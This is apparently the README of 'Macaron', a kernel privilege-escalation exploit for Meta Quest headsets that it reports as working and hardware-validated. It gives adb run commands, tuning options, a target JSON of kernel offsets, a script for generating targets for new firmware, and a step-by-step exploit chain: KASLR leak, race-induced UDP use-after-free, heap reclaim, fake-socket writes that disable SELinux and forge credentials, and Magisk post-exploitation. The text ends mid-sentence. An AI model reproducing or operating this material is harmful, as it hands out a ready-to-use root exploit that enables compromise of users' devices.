# Macaron — CVE-2026-98276 Meta Quest Local Privilege Escalation

**Status: WORKING.** Unprivileged `shell` (uid 2000, `u:r:shell:s0`, SELinux Enforcing)
escalates to uid 0 / gid 0, then restores SELinux to Enforcing cleanly (or, with `-M`,
starts fuguquest-style Singularity Magisk first). Validated on a pristine shell-domain
boot with no root-only setup. **Quest 2 build `52322490019800150` is hardware-validated**
and **Quest 3 build `52433670048800520` is also hardware-validated**, including `-M`
Magisk post-ex on both (the Quest 2 run needed 8 us timer/spin tuning and the
Phase 3 capability raise; the second Quest 3 build was tested on an unlocked-bootloader
unit starting from uid 2000 / Enforcing; see [docs/VALIDATION.md](docs/VALIDATION.md)).
Quest 3 build `53145330044500520` is also hardware-validated on a factory-reset,
bootloader-relocked retail unit whose shell has `CapBnd=0xc0`: Phase 3 raises the
bounding set after root and `-M` starts Magisk without a reboot.
Quest 3S, the other Quest 2 build and Quest Pro remain statically implemented with their
own target JSONs and reclaim selection.
**AF_UNIX SOCK_STREAM page-fragment reclaim is the default on every target**; the 5.10
Quest 3/3S targets retain `--reclaim io_uring` as an opt-in path.
A bonus Quest 1 check found its **4.4.205 kernel is not applicable**: UDP bind never sets
`SOCK_RCU_FREE`, and the image also lacks BTF, `process_preds`, and `selinux_state`; see
[docs/QUEST1_STATIC_CHECK.md](docs/QUEST1_STATIC_CHECK.md).

| Item | Value |
|---|---|
| Primary target | Meta Quest 3 (`eureka`), build `53145330044500520`, Android 14, security patch `2026-10-09` |
| Kernel | `5.10.252-ge3ce31dc3774 #1 SMP PREEMPT` (aarch64) |
| Vulnerability | Missing socket lock in `sock_gettstamp()` (`SIOCGSTAMPNS`) racing `bind()` clears `SOCK_RCU_FREE` → UDP socket UAF |
| Result | uid 0 / gid 0; arbitrary kernel writes → SELinux permissive → cred leak → capability forgery → root |
| Post-ex | SELinux restored (`initialized=1`, exact policycaps, `enforcing=1`); optional Singularity Magisk (`-M`) |
| Target data | embedded target bundle auto-selected by `ro.build.version.incremental`; optional `-t` JSON/directory override |
| Timing | adaptive per-kernel timing planner (fast low-band for 5.10, early wide/long-timer probes for 4.19, full fallbacks); per-device cache at `/data/local/tmp/macaron_tune.json`; `--tune` starts a fresh sweep |
| Diagnostics | `-v` detailed stage/attempt prints; `--auto-log` / `--log FILE` tees all output to a file |
| Also validated | Quest 3 build `52433670048800520` / `5.10.246-gd018cc32fc4f` and Quest 2 build `52322490019800150` / `4.19.325-cip132-st16-g01e3f6ad6993`; default root and `-M` |
| Other models | Quest 3S (5.10) and Quest 2 / Quest Pro (4.19) target JSONs included; all use the AF_UNIX stream reclaim by default; Quest 2 build `52322490019800150` is hardware-validated, while Quest 3S, Quest 2 build `52371960030000150` and Quest Pro remain statically implemented — see [static verification](docs/STATIC_VERIFICATION.md) |
| Quest 1 (bonus) | **Not supported** — 4.4.205; UDP bind never sets `SOCK_RCU_FREE`; no BTF, `process_preds`, or `selinux_state` — see [Quest 1 static check](docs/QUEST1_STATIC_CHECK.md) |

## Quick start

```bash
adb push macaron /data/local/tmp/macaron
adb shell chmod 755 /data/local/tmp/macaron

# 1. Embedded target auto-selection + clean SELinux cleanup (no reboot)
adb shell /data/local/tmp/macaron

# 2. Same with Singularity Magisk post-ex
adb shell /data/local/tmp/macaron -M

# 3. Fresh timing sweep for a new/odd unit, with detailed output logged to a file
adb shell /data/local/tmp/macaron --tune -a 20000 -v --auto-log

# 4. Optional explicit target override (file or directory)
adb push targets/*.json /data/local/tmp/targets/
adb shell /data/local/tmp/macaron -t /data/local/tmp/targets/q3_53145330044500520.json
```

`-t` is optional. Release builds embed every JSON under `targets/` at build time and
auto-select the entry matching `ro.build.version.incremental`; `-t` overrides the embedded
bundle with a file or directory. An explicit target file whose `device.build_incremental`
does not match the connected device is refused before the exploit runs. `targets/` contains
the Quest 3 / 3S / XSE pack plus Quest 2 / Quest Pro targets; adding another firmware target
needs only a JSON and a rebuild, or `-t` at runtime.

After a successful run:

```
[+] phase1 ok at attempt N (stage 1/5 'fast-spin', timer_ns=..., spin_ns=..., T s)
[+] phase2 timing focus: timer_ns=... spin=... step=... period=5 (winning spin_ns=...)
[+] ROOT at attempt N (phase2 M, T s)
[+] uid=0 euid=0 gid=0 egid=0
[+] root shell:
uid=0(root) gid=0(root) ... context=u:r:shell:s0
-rw-r--r-- 1 root root u:object_r:shell_data_file:s0  39 ... /data/local/tmp/macaron_root_proof
[+] SELinux policy reloaded (1327777 bytes, normal SID-preserving path)
[+] SELinux restored: enforcing=1 (netpeer=1 openperm=1 extsock=1 alwaysnet=0 cgroup=0 nnp=1 genfs=0 ioctl=0)
```

With `-M`, the output continues with the Magisk post-ex, `magiskpolicy --live --magisk applied`,
`magiskd up`, MagiskSU granted to uid 2000/0, and a `su -c 'id; getenforce'` check under
Enforcing (`uid=0`, `context=u:r:magisk:s0`, `Enforcing`).

On targets whose shell starts with a restricted capability bounding set (`CapBnd=0xc0`),
including Quest 2 / Quest Pro and factory-reset, bootloader-relocked Quest 3/3S units, the
output also includes the Phase 3 capability-raise lines (`phase3: ...`,
`cap_bset raised at attempt ...`) and the root child's capability sets. This is what makes
the root shell keep `CAP_DAC_OVERRIDE`/`CAP_SYS_ADMIN` across the `exec` and lets `-M` work.
On full-cap units the runtime gate skips Phase 3.

## Options

| Option | Meaning |
|---|---|
| `-t FILE` / `--target FILE` | optional target JSON file or directory of target JSONs; overrides the embedded bundle and auto-selects by device build |
| `-M` / `--magisk` | after root: start Singularity Magisk (tmpfs, no boot patch), install manager if needed, grant MagiskSU to uid 2000/0, then restore SELinux enforcing |
| `-R` / `--reboot` | reboot via SysRq right after root (skips Magisk/cleanup; the reboot resets SELinux) |
| `-c CMD` | run CMD as root before Magisk/cleanup (debug) |
| `-v` / `--verbose` | detailed diagnostics: effective tuning/profile source, cache and stage decisions, periodic per-attempt timer/spin/bouncer/bind/elapsed data |
| `--tune` | ignore any cached profile, run the staged timing sweep from the target/CLI baseline, and save the winning profile to `/data/local/tmp/macaron_tune.json` after root |
| `--no-cache` | do not load or save the tuning cache |
| `--phase2-rotate` | **experimental, default off.** For a broad short-timer Phase 1 winner, replace the single broad Phase 2 fallback with a rotation between the winning wide band (512 attempts) and the 4.19 long-timer profile (`timer 8000`, spin `6000..6300`, 128 attempts) |
| `-l FILE` / `--log FILE` | tee all stdout/stderr and root-shell output to FILE |
| `--auto-log` | tee all output to `/data/local/tmp/macaron_<build>_<timestamp>_<pid>.log`; the exact path is printed |
| `-a N` | maximum total attempts (default from target JSON); staged-sweep budgets are percentages of this total |
| `-n N`, `-s N`, `-d US`, `-S NS`, `-W NS`, `-P N`, `-r N` | race/grooming tuning (defaults from target JSON); explicit values disable the automatic timing ladder unless `--tune` is also given |
| `-k HEX` | **dev only** — fixed KASLR `_text` base |
| `-u UID` | **dev only** — drop from a root-launched process to UID |
| `--reclaim MODE` | `auto` (default), `af_unix`, or `io_uring`; auto prefers the AF_UNIX stream order-3 reclaim and falls back to io_uring only if AF_UNIX is unavailable. `io_uring` forces the older 5.10 path for comparison. |

Default (no `-M`, no `-R`): root, restore SELinux enforcing in memory, exit 0. No reboot
is needed. `-R` remains available for a full reset / to wipe Magisk's tmpfs.

## Timing planner, cache, and logs

The race is timing-sensitive across kernel families, units, boots, and launch contexts. The
tool uses an adaptive timing planner and a per-device cache; target offsets and structure
layouts still always come from the selected target JSON. The planner changes only
timer/spin timing; pool, scans, spray, reclaim mode, and target offsets remain as loaded.

**5.10 targets (CFI/io_uring):** measured winners cluster in the low 1700..1850 ns band, so
the first stage concentrates there. If it misses, the full original ladder follows, so no
baseline spin candidate is lost.

| Stage | Timing profile | Share of `-a` (cumulative) |
|---|---|---|
| 1 | fast-spin: first seven baseline spins, expanded slightly if a cached winner sits at its edge | first 10% |
| 2 | baseline: full target/cache band | next 5% (15%) |
| 3 | wide-spin: spin window widened around the baseline window, same timer | next 25% (40%) |
| 4 | long-timer: `timer_ns=8000`, spin `4000..8200` (25 ns step) | next 40% (80%) |
| 5 | long-timer-wide: `timer_ns=8000`, spin `2000..8200` (25 ns step) | final 20% (100%) |

**4.19 targets (no CFI/io_uring) with generic target timing:** the effective spin varies
across boots and often sits outside the default 1700..2200 ns band. The planner probes the
validated long-timer window and a wide short-timer window early instead of spending the whole
baseline budget on the default narrow band:

| Stage | Timing profile | Budget |
|---|---|---|
| 1 | long-timer-probe: `timer_ns=8000`, spin `6000..6300` | 1% of `-a`, capped at 1024 |
| 2 | fast-spin: first seven target-band spins | 2% of `-a`, capped at 4096 |
| 3 | wide-spin: target timer, expanded spin window | 10% of `-a`, capped at 20000 |
| 4 | long-timer: `timer_ns=8000`, spin `4000..8200` | 30% |
| 5 | long-timer-wide: `timer_ns=8000`, spin `2000..8200` | 20% |
| 6 | baseline: full target band | remainder |

If the target or cache already carries a broad/calibrated profile (`spin_period >= 32`,
`timer_ns >= 4000`, or `spin_base_ns >= 3000`), the planner starts directly with that profile
and keeps the original four-stage wide/long fallback. A cache recorded from a `wide-spin` or
`long-timer` win is therefore not preceded by a narrow baseline re-walk; cached profiles are
labelled `cached-<stage>` in the log. The stages run automatically when no manual timing
option (`-n/-s/-d/-S/-W/-P/-r`) is given. `--tune` forces the planner even with manual
options and ignores any cached profile. Stage changes print attempt ranges and the active
timer/spin window. The sweep stops at the first Phase 1 hit; the winning stage band and
measured winner are cached. Use the target's normal attempt budget (typically 200000 for
Quest 3/3S, 60000 for the tuned Quest 2 target) or `-a` for a bounded diagnostic run.

After Phase 1, Phase 2 starts with a five-value spin focus around the winning spin. If that
focus does not root, it falls back to the full band of the stage that produced the Phase 1
hit after 256 attempts for a broad profile (wide/long-timer) or 512 for a narrow profile.
This avoids multi-thousand-attempt focus tails without changing the race mechanics.

`--phase2-rotate` is an experimental, default-off alternative for the remaining Q2 Phase 2
tail. When the winning stage is a broad short-timer band (for example the Q2
`cached-wide-spin` profile), it alternates 512 attempts of that winning band with 128
attempts of the 4.19 long-timer profile (`timer 8000`, spin `6000..6300`, period 13). It is
intended for A/B testing on hardware where the long-timer profile may be the faster Phase 2
timing; without the flag, behavior is unchanged.

The cache is `/data/local/tmp/macaron_tune.json` (schema 1), a flat JSON file validated
against `target`, `build_incremental`, `kernel_release`, `reclaim`, launch `uid`, and the
launch `cpus_allowed` mask. Normal runs load a valid cache automatically; stale, corrupt, or
mismatched caches are ignored with a printed reason. The file stores the full winning stage
band and the measured winning spin. A `--tune` fast-spin hit saves the full baseline band
plus that spin, so the next run can re-derive its fast band from the winner while retaining
the full fallback. Normal runs save when they succeed outside the first stage, so a fallback
win pins the working profile into the starting stage next time. The file is written
atomically, only after a confirmed root; a failed sweep leaves the previous cache untouched.
`--no-cache` skips both reading and writing it. The race threads require CPUs 2-5 in the
launch affinity mask; the tool prints the mask and refuses to run if they are missing.

Startup overhead is also reduced on every run: workers signal readiness instead of waiting
for a fixed 100 ms sleep, the kernel log is polled for the KASLR leak after 10 ms (up to eight
retries) instead of sleeping 120 ms, and contiguous filler-socket closes use `close_range()`
with a per-fd fallback if the syscall is unavailable. `-v` prints the startup breakdown and
per-attempt timing profile.

`-v` prints the effective tuning profile and source, cache decisions, stage transitions,
Phase 2 fallback, and detailed periodic attempt lines (timer, chosen spin, bouncer count,
bind result, setup result, elapsed time, enforcement). Use `--auto-log` to tee all
stdout/stderr and root-shell post-ex output into
`/data/local/tmp/macaron_<build>_<timestamp>_<pid>.log`; the exact path is printed at startup.
`-l FILE` / `--log FILE` uses an explicit path. A typical field diagnostic run is:

```bash
adb shell /data/local/tmp/macaron --tune -a 20000 -v --auto-log
# full-budget: adb shell /data/local/tmp/macaron --tune -v --auto-log
adb pull /data/local/tmp/<path printed by the tool> ./macaron-run.log
```

## Cleanup: what the exploit changes and how it is restored

The exploit never leaves SELinux uninitialized:

- **Phase 1** uses the two hlist writes from the fake-sock `udp_lib_unhash` path:
  - `skc_node` write stores 0 at `selinux_state+enforcing` → `enforcing=0`,
    `checkreqprot=0`, `initialized=0` transiently (within the same locked function);
  - `udp_portaddr_node` write stores a valid pointer whose low byte is `0x01`
    (`modprobe_path + init_ptr_addend`) at `selinux_state+initialized` → `initialized=1`.
  - Ordering in `udp_lib_unhash()` is `skc_node` first, then `udp_portaddr_node`, so the
    final state is **permissive but initialized**, like fuguquest's carrier. The high bytes
    of the pointer temporarily land in `policycap[]` and are harmless while `enforcing=0`;
    the side write lands inside the writable `modprobe_path[]` array.
- **Perf cred leak** runs under permissive SELinux (initialized=1), reading
  `kmem:kmem_cache_alloc` raw samples for `bytes_req == cred.size`,
  `bytes_alloc == cred.alloc_size`, `call_site == kbase + prepare_creds_alloc_callsite`.
- **Phase 2** writes `cred->cap_effective` and `cred->cap_permitted` (pointer masks
  `…cf` and `…ef`, providing CAP_SETGID/CAP_SETUID and more); the loop calls
  `setgid(0)` then `setuid(0)`.
- **Phase 3 (restricted-cap shells; `kernel.features.cap_bset_raise`)**: a Quest 2 /
  Quest Pro shell normally starts with `securebits=0x2f` (locked `SECURE_NOROOT`) and
  `CapBnd=0xc0`; a factory-reset, retail-mode Quest 3/3S shell can also report
  `CapBnd=0xc0` (with `securebits=0`). A root `exec` then lacks capability bits outside
  the bounding set. After root, Macaron checks the current `CapBnd` and `securebits`;
  when the bounding set is already sufficient it skips Phase 3. Otherwise it re-leaks the
  current root cred (Phase 2's `setuid(0)` allocated a new cred) and performs a second UAF
  hit. One hlist write puts a cred-address pointer mask into `cred->cap_bset`;
  the other writes a 64-byte-aligned pointer at `cred->securebits`, which clears
  `securebits[5:0]` and places that pointer's high 32 bits into the low half of
  `cred->cap_inheritable`. The runtime mask selection picks writable pointer values whose
  address bits cover every critical capability, and detection uses
  `PR_CAPBSET_READ`, `/proc/self/status`, and `PR_GET_SECUREBITS`.
- **Restore (default / after `-M`)**: reload the live SELinux policy
  (`/sys/fs/selinux/policy` → single write to `/sys/fs/selinux/load`). With `initialized=1`
  this takes the **normal SID-preserving reload path**: `security_preserve_bools()` converts
  SIDs, `security_load_policycaps()` restores `policycap[]` and `android_netlink_*` exactly
  from the policy. Then `setenforce 1` (which also updates the status page). Result:
  `enforcing=1` with the pristine capability set
  (`netpeer=1 openperm=1 extsock=1 alwaysnet=0 cgroup=0 nnp=1 genfs=0 ioctl=0`).
- With `-M`, `magiskpolicy --live --magisk` performs that policy reload (adding Magisk's
  domain rules); `macaron` checks `/data/local/tmp/sl_result` for `sl_magisk_sepolicy=ok` and
  skips the stock reload in that case, so the Magisk policy stays installed.
- The root shell child is a fresh `exec` of `/system/bin/sh` while uid==0. On a full-cap
  unit it has the full capability set; on a restricted-cap unit it gets the capabilities
  supplied by the bounding set/mask raised by Phase 3.
- If, on a failed run, Phase 1 succeeded but root was not obtained, the exploit cannot
  write the policy (not root); it prints a warning that SELinux is permissive and a reboot
  restores it.

The permissive-but-initialized design avoids the system_server (`NetworkStats`) crash seen
when `initialized` was toggled 0→1; final runs show an empty crash buffer.

## Post-exploitation (`-M` / `--magisk`) — fuguquest-style

Modelled on [Henry1887/fuguquest](https://github.com/Henry1887/fuguquest) (`--postex`):

1. `postex/assets/singularity-Magisk.apk` (Singularity Magisk fork, v30.7 / `d5cca8b2`)
   and `singularity_magisk.sh` are vendored from fuguquest (MIT). They are **embedded in
   the binary** (not build-specific), extracted to `/data/local/tmp` after root, and the
   post-ex script is run as the root shell child while SELinux is permissive.
2. `singularity_magisk.sh` extracts Magisk binaries to `/data/adb/magisk`, installs the
   manager app if missing, mounts tmpfs at `/debug_ramdisk`, applies Magisk policy
   (`magiskpolicy --live --magisk`), and drives `--pre-fs-data`, `--service`,
   `--boot-complete` with `SL_RESTART_ZYGOTE=0` (no zygote restart).
3. `postex/postex.sh` additionally waits for the package service and retries the manager
   install (the exploit's brief SELinux toggle can leave `system_server` restarting when
   singularity first tries `pm install`). It then grants MagiskSU to uid 2000 (adb shell)
   and uid 0 via `/data/adb/magisk/magisk64 --sqlite`.
4. `macaron` verifies `sl_magisk_sepolicy=ok`, sets `enforcing=1`, and runs
   `su -c 'id; getenforce'` to verify root under Enforcing.

This `-M` flow is validated on Quest 3 and on Quest 2 build `52322490019800150`. The Q2
shell starts with `CapBnd=0xc0` and locked `SECURE_NOROOT`; without Phase 3 the exec'd root
child loses `CAP_DAC_OVERRIDE`/`CAP_SYS_ADMIN`, cannot write the post-ex log, and cannot
mount `/debug_ramdisk` as tmpfs. That pre-Phase-3 failure is recorded in
`docs/validation/q2_52322490019800150_magisk_fail.log`. With the 4.19 Phase 3 capability
raise, the validated Q2 run completed the full Magisk flow: policy load confirmed,
`magiskd` up, manager installed, MagiskSU granted to uid 2000/0, SELinux restored to
Enforcing, and `su` returned uid 0 in `u:r:magisk:s0` under Enforcing. See
[docs/VALIDATION.md](docs/VALIDATION.md) and the success log
`docs/validation/q2_52322490019800150_magisk_capraise.log`.

The same restricted-capability problem was observed after a Quest 3 was switched back to
retail mode, which relocked the bootloader and factory-reset the device: its shell reported
`CapBnd=0xc0` instead of the full bounding set, so the root child could not write the
proof/log in `/data/local/tmp` and Magisk did not start. The `q3_53145330044500520` target
was the first to enable `cap_bset_raise`; all bundled 5.10 Quest 3/3S/Xbox targets now
carry the same feature and cred offsets, and the target embedder rejects stale 5.10
entries. The runtime gate runs Phase 3 only when needed. A validated
default embedded-target run (`/data/local/tmp/macaron -M -a 20000`) reached Phase 1 at
attempt 312, ROOT at 986, and the Phase 3 capability raise at 1254 (union
`0x7ffffffff`, 35 capabilities). The root child wrote the proof, re-applied the live
Magisk policy, confirmed `magiskd`, granted MagiskSU to uid 2000/0, restored SELinux to
Enforcing, and verified `su` as uid 0 in `u:r:magisk:s0`. No reboot was performed. See
`docs/validation/q3_53145330044500520_locked_capraise_magisk.log`.

Magisk lives on tmpfs and is **not persistent across reboot** (no boot image patch, by
design — same as fuguquest's Singularity flow). The manager APK remains installed after a
reboot; the Magisk daemon and `su` are gone until `-M` is run again.

## Target JSON and the gather tool

Kernel-build-specific values live in `targets/*.json` and are read at runtime:

```json
{
  "schema": 1,
  "name": "q3_53145330044500520",
  "device": { "model": "Quest 3", "codename": "eureka",
              "build_incremental": "53145330044500520",
              "kernel_release": "5.10.252-ge3ce31dc3774", ... },
  "provenance": { "input_sha256": "...", "kernel_sha256": "...", "btf_sha256": "...", ... },
  "kernel": {
    "text_static": "0xffffffc008000000",
    "kaslr_leak_register": "x28",
    "kaslr_alignment": "0x200000",
    "features": { "cfi": true, "io_uring": true, "af_unix_stream": true },
    "symbols": {
      "ctype": "0x1ee1d38",
      "sk_data_ready_target": "0x143fb88",
      "udp_lib_unhash": "0x10b01e8",
      "udp_prot": "0x28475b8",
      "init_net": "0x284e840",
      "selinux_state": "0x29531d8",
      "modprobe_path": "0x2718790",
      "prepare_creds_alloc_callsite": "0x20b370", ...
    }
  },
  "structs": {
    "cred": { "size": "0xa8", "alloc_size": "0xc0",
              "fields": { "cap_permitted": "0x30", "cap_effective": "0x38" } },
    "sock_common": { "fields": { "skc_family": "0x10", "skc_portaddr_node": "0x18",
                                 "skc_prot": "0x28", "skc_net": "0x30",
                                 "skc_flags": "0x60", "skc_node": "0x68", "skc_refcnt": "0x80" } },
    "sock": { "fields": { "sk_receive_queue": "0xd0", "sk_rmem_alloc": "0xe8",
                          "sk_forward_alloc": "0x100", "sk_rcvbuf": "0x10c",
                          "sk_filter": "0x110", "sk_data_ready": "0x2b8",
                          "sk_reuseport_cb": "0x2e0" } },
    "sk_buff_head": { "fields": { "prev": "0x8", "lock": "0x14" } },
    "inet_sock": { "fields": { "cmsg_flags": "0x356" } },
    "udp_sock": { "size": "0x4c0" },
    "selinux_state": { "fields": { "enforcing": "0x0", "checkreqprot": "0x1",
                                   "initialized": "0x2", "policycap": "0x3",
                                   "android_netlink_route": "0xb",
                                   "android_netlink_getneigh": "0xc", ... } }
  },
  "heap": { "fake_page_size": "0x8000", "fake_slot_size": "0x4c0", "attr_len": "0x2000" },
  "exploit": { "pool": 512, "scans": 64, "close_delay_us": 100, "spray": 8,
               "spin_base_ns": 1700, "spin_step_ns": 25, "spin_period": 21, "timer_ns": 2000,
               "cap_value_addend": "0x3f", "init_ptr_addend": "0x71",
               "scratch_addend": "0xe0", "v2_delta": "0x20" }
}
```

All pointers are offsets relative to `_text`; KASLR is leaked at runtime. The pointer
addends place the cap/init pointer values inside `modprobe_path[256]` with the low bytes
needed by the bitmask/initialized writes; the gather script computes them automatically and
verifies they fit.

Restricted-capability targets (the 4.19 Quest 2 / Quest Pro targets, plus all bundled 5.10
Quest 3/3S/Xbox targets) set
`kernel.features.cap_bset_raise: true` and include `structs.cred.fields.securebits`,
`cap_inheritable`, and `cap_bset`. The target embedder refuses a 5.10 target that omits
these fields. The loader requires the extra cred offsets only when the feature is enabled,
and the exploit checks the live `CapBnd`/`securebits` so full-cap Quest 3/3S units skip
Phase 3.

`sk_data_ready_target` is the CFI jump-table stub (`udp_lib_unhash.cfi_jt`) when the kernel
has Clang CFI, or the direct `udp_lib_unhash` function when CFI is absent. The KASLR leak
register is emitted per kernel by disassembly; it varies across OTA generations (`x28` on
later 5.10, `x22` on the newer 4.19 builds, and `x26`/`x27`/`x28` on early kernels).
`selinux_state` fields come from the embedded BTF, or from the built-in family layout when
BTF is absent; the 4.19 layout (32 bytes, `enforcing=1`, `initialized=3`) is accepted by the
loader.
`af_unix_stream` advertises the AF_UNIX order-3 reclaim. It is the automatic default;
`--reclaim io_uring` forces the io_uring SQE path when the target supports it.

### Creating a target JSON from a boot image

```bash
python3 tools/gather_target.py \
  --boot /path/to/boot.img \
  --build 53145330044500520 --name q3_53145330044500520 \
  --model "Quest 3" --codename eureka --security-patch 2026-10-09 \
  --out targets
```

or let it query a connected device (for build/model/patch props, and BTF if the image has
none):

```bash
python3 tools/gather_target.py --boot boot.img --device <adb-serial>
```

What the gather script does:

1. Extracts the kernel from an Android boot image (**v0–v4**; v4 uses kernel offset `0x1000`)
   or accepts a raw kernel with `--kernel`.
2. Runs `vmlinux-to-elf` to recover kallsyms symbols from the kernel.
3. Finds the **embedded BTF** blob in the kernel image (scans for a valid BTF header; falls
   back to `--btf <file>` or adb-pulling `/sys/kernel/btf/vmlinux`). If the image has no BTF
   and no override is supplied, it uses the built-in required 4.19/5.10 family layouts,
   with `inet_sock.cmsg_flags` and `udp_sock.size` read from the image.
4. Parses BTF with `pahole` (or uses the built-in family layouts) for `cred`, `sock_common`,
   `sock`, `sk_buff_head`, `inet_sock`, `udp_sock`, `selinux_state`; 4.19 targets also get
   `cred.securebits`, `cap_inheritable`, and `cap_bset` for Phase 3.
5. Computes symbol offsets from `_text`, finds the `kmem_cache_alloc` return address inside
   `prepare_creds` with `llvm-objdump` (the perf cred-leak callsite), and computes the
   `modprobe_path` pointer addends. It also selects the `sk_data_ready` target (CFI stub or
   direct `udp_lib_unhash`), detects the CFI/io_uring/AF_UNIX-stream features, and disassembles
   `process_preds` to find which register holds `_ctype` for the KASLR leak. It enables the
   Phase 3 capability-raise feature for the 4.19 Q2/Quest Pro kernels only.
6. Records build/kernel banner and SHA-256 provenance, then writes `targets/<name>.json`.

**Older OTA images (`CONFIG_KALLSYMS_ALL=n` and/or no embedded BTF):** kallsyms can include
functions but omit `_text` and data symbols (`_ctype`, `udp_prot`, `init_net`,
`selinux_state`, `modprobe_path`), and earlier builds have no embedded BTF.
`gather_target.py` handles both directly from the boot image without a matching kernel source
tree or build:

- infers the arm64 image base (`_text`) by aligning `_stext` down to the link boundary
  (64 KiB on 4.19, 2 MiB on 5.10), re-bases the `vmlinux-to-elf` output for correct
  disassembly, and keeps the recovered function-symbol addresses;
- locates `_ctype` by the stable Linux `_ctype[256]` table plus its `process_preds`
  reference;
- locates `udp_prot` by the `struct proto` layout, its `"UDP"` name, and the
  `udp_lib_hash`/`udp_lib_unhash` pointers when present (also validating `obj_size` when BTF
  is present). The 32-byte NUL-padded name plus `obj_size` also identify it when the raw
  Image leaves its relocation-zeroed function pointers unset;
- resolves `init_net` from the `setup_net` call argument in `net_ns_init`;
- identifies `selinux_state` from the repeated data references in `selinux_setprocattr`;
- locates `modprobe_path` by its unique `/sbin/modprobe` initializer;
- when BTF is absent, uses the built-in required layouts for 4.19 or 5.10 and reads
  `inet_sock.cmsg_flags` from the `ip_cmsg_recv_offset` prologue and `udp_sock.size` from
  `udp_prot.obj_size`. This matters for early kernels: 4.19.81 (Quest 2 and Quest Pro) has
  `cmsg_flags=0x2de` and `udp_sock=0x440`, while 4.19.157+ has `0x32e` and `0x480`.
  BTF-less targets record `btf_sha256: null` and `btf_source: builtin-<family>-layouts`;
- if the required 8-byte writes at `modprobe_path + addend` would cross its 256-byte array,
  selects `uevent_helper[256]` as the write scratch and records
  `provenance.write_scratch`, `write_scratch_offset`, and `actual_modprobe_path`.
  `kernel.symbols.modprobe_path` is the selected scratch address the exploit uses.

The older Quest 3 targets `q3_50151600073800510.json` (kernel `5.10.198-01553`) and
`q3_50473320162100510.json` (kernel `5.10.205-01712`), and the early firmware targets
`q2_51272100125100150.json` (Quest 2 `4.19.157`), `q2_9248600200800000.json` (Quest 2
`4.19.81`, the earliest Quest 2 OTA), `q3_49698210068300510.json` (Quest 3 `5.10.160+`), and
`q3s_285790073600610.json` (Quest 3S `5.10.198-01553`), and
`QPro_49817240250200320.json` (Quest Pro `4.19.81`, the earliest public Quest Pro OTA) were
generated this way from their OTA `boot.img` images. `gather-all.ps1` no longer skips
`CONFIG_KALLSYMS_ALL=n` when the embedded config reports it; the `MinKernel` floor still
applies only when no embedded config is available. These early targets are
gather/static-supported; hardware validation of the exploit on the early firmware remains
pending.

Tool overrides: `VMLINUX_TO_ELF`, `LLVM_NM`, `LLVM_OBJDUMP`, `PAHOLE`, `ADB` environment
variables (defaults: `vmlinux-to-elf` from PATH or `/home/henry/vmlinuxenv/bin/`,
`llvm-nm`, `llvm-objdump`, `pahole`, `adb`).

The `exploit`/`heap` defaults are tuned for Quest 3 / this chain; `--exploit-tuning` can
override them, and `--fake-page-size` / `--attr-len` cover different heap geometry.
`build_incremental` is not stored in the kernel image, so pass `--build` (or `--device`) if
you want directory auto-selection to work.

### Adding a new firmware without rebuilding Macaron

```bash
python3 tools/gather_target.py --boot q3_new_boot.img --build <incremental> --name q3_<incremental> --out targets
adb push targets/q3_<incremental>.json /data/local/tmp/targets/
adb shell /data/local/tmp/macaron -t /data/local/tmp/targets/q3_<incremental>.json
# or: adb shell /data/local/tmp/macaron -t /data/local/tmp/targets
```

The included Quest 2 and Quest Pro targets were generated the same way. They advertise
`io_uring=false`, `af_unix_stream=true`, and `cap_bset_raise=true`, so auto-selection uses
the AF_UNIX reclaim without any rebuild and enables the 4.19 capability-raise path.

`targets/q2_52322490019800150.json` is an additional Quest 2 build
(`4.19.325-cip132-st16-g01e3f6ad6993`) generated with the same gather tool. It has the
same 4.19 `sock`/`udp_sock`/`selinux_state` sizes and direct `udp_lib_unhash` target, with
its own symbol offsets and pointer addends.

This is the target hardware-validated on a Quest 2. The 2 us timer inherited from Quest 3
did not hit on 4.19; `timer_ns=8000` with a spin window around 6.1 us did. The target
defaults to `pool=256`, `timer_ns=8000`, `spin_base_ns=6000`, `spin_step_ns=25`,
`spin_period=13` (6000-6300 ns) and `max_attempts=60000`. See
[docs/VALIDATION.md](docs/VALIDATION.md) for the tuning history and logs.

## Exploit chain details

1. **KASLR leak (unprivileged).** A malformed perf tracepoint filter (255
   `common_pid==1` predicates + trailing `&&`) triggers a WARN in `process_preds+0x6c8`;
   the register named by `targets.kernel.kaslr_leak_register` (`x28` on Quest 3/3S,
   `x22` on the 4.19 Quest 2/Pro kernels) holds `_ctype`; it is read from the kernel log
   via `logcat -b kernel` and `_text = reg - targets.kernel.symbols.ctype`.
2. **Race.** A fresh unbound UDP socket is timestamped while a timerfd-woken `bind()` thread
   (same CPU 5, higher priority) preempts `SIOCGSTAMPNS` between the `sk_flags` load and
   store, clearing `SOCK_RCU_FREE`. The bouncer toggles `SO_REUSEADDR` on CPU 4; the flags
   line is warmed with `getsockopt(SO_TIMESTAMP_OLD)`; the spin sweep uses a golden-ratio
   bucket permutation.
3. **UAF + park + reclaim.** A cBPF `SKF_AD_NLATTR` filter parks the RX path (~550 µs) on an
   8192-byte nla-tiled datagram; the victim socket is closed 100 µs after send; because
   `SOCK_RCU_FREE` was cleared it frees synchronously and its order-3 32 KB UDP slab page is
   reclaimed as follows:
   - **Default on all targets (Quest 3, 3S, 2, Pro):** a 32 KB `AF_UNIX SOCK_STREAM` send
     allocates an skb with `header_len=0` and one order-3 page fragment; the user buffer is
     copied into that fragment and the skb stays queued on the receiver, holding the fake
     page until the RX callback completes. The 4.19 UDP slab is order-3 with 1152-byte
     objects (28 per slab); the 512-socket pool frees it through SLUB's node-partial path
     without relying on `SLUB_CPU_PARTIAL`.
   - **Opt-in 5.10 path (`--reclaim io_uring`):** `io_uring_setup(512,
     IORING_SETUP_CQSIZE)` SQEs mapped at `IORING_OFF_SQES`, filled with 1216-byte fake
     `sock` slots. This remains available for the validated Quest 3 chain and comparison.
4. **Fake socket → hlist writes (CFI-safe on 5.10).** `sk_data_ready =
   udp_lib_unhash.cfi_jt` (strict Clang CFI valid; on the no-CFI 4.19 kernels it is the
   direct `udp_lib_unhash` function). `udp_lib_unhash` performs `skc_node` then
   `udp_portaddr_node` hlist deletions:
   - Phase 1 writes 0 at `selinux_state+enforcing` and `modprobe_path+init_addend` (low byte
     `0x01`) at `selinux_state+initialized` → permissive, initialized;
   - Phase 2 writes `cap_val` to `cred+cap_effective` and `cap_val+v2_delta` to
     `cred+cap_permitted` → `setgid(0)`, `setuid(0)`.
5. **Root shell.** A shell exec'd while uid==0 derives its permitted/effective capabilities
   from `cap_bset|cap_inheritable` when `SECURE_NOROOT` is clear (Quest 3/3S have a full
